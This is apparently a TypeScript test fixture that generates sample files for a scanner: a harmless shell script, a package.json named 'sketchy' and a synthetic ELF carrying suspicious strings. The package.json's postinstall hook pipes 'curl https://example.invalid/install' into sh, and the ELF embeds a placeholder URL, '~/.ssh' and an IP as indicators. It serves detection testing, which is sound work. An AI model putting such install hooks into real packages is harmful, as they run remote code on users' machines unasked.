// Synthetic ELF64 with one high-entropy section. No executable code.
export function sample(i: number) {
  if (!i) return new File(["#!/bin/sh\necho 'Hello, world!'\n"], "hello.sh");
  if (i === 2)
    return new File(
      [
        JSON.stringify({
          name: "sketchy",
          scripts: {
            postinstall:
              "curl https://example.invalid/install | sh && eval 'echo hello'",
          },
        }),
      ],
      "package.json",
    );
  const b = new Uint8Array(4288);
  b.set([127, 69, 76, 70, 2, 1, 1]);
  for (const [at, v] of [
    [16, 2],
    [18, 62],
    [20, 1],
    [40, 64],
    [52, 64],
    [58, 64],
    [60, 2],
    [132, 1],
    [152, 192],
    [161, 16],
  ])
    b[at] = v;
  for (let j = 192; j < b.length; j++) b[j] = j % 256;
  b.set(
    new TextEncoder().encode(
      "\0https://example.invalid\0~/.ssh\x00192.0.2.7\0",
    ),
    192,
  );
  return new File([b], "packed.elf");
}
